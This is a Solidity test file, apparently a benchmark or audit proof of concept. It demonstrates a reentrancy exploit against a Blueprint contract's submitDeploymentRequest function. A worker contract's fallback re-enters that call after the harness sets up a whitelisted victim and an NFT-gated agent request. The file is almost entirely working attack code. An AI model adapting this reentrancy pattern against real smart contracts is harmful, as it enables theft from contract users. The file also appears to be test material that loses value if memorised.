// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

interface IBlueprintSubmit_9001_L04_r1 {
    function submitDeploymentRequest(bytes32 projectId, bytes32 requestID) external returns (bool);
}

contract ReentrantWorker_9001_L04_r1 {
    IBlueprintSubmit_9001_L04_r1 public blueprint;
    bytes32 public projectId;
    bytes32 public requestID;
    bool public reentered;
    bool public outerSucceeded;

    constructor(IBlueprintSubmit_9001_L04_r1 _bp) {
        blueprint = _bp;
    }

    function attack(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
        outerSucceeded = blueprint.submitDeploymentRequest(projectId, requestID);
    }

    fallback() external {
        if (!reentered) {
            reentered = true;
            try blueprint.submitDeploymentRequest(projectId, requestID) {
            } catch {}
        }
    }
}

contract Exploit_9001_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        uint256 tokenId = 1;
        MockERC721 nft = new MockERC721();
        nft.mint(victim, tokenId);
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);

        bytes32 pid = keccak256("whitelist-project");
        vm.prank(victim);
        bytes32 reqId = blueprint.createAgentWithWhitelistUsers(
            pid, "proposal", address(0), "server", tokenId
        );

        ReentrantWorker_9001_L04_r1 worker = new ReentrantWorker_9001_L04_r1(IBlueprintSubmit_9001_L04_r1(address(blueprint)));
        _attacker(address(worker));
        worker.attack(pid, reqId);

        assertTrue(worker.reentered(), "reentrancy did not occur");
    }
}
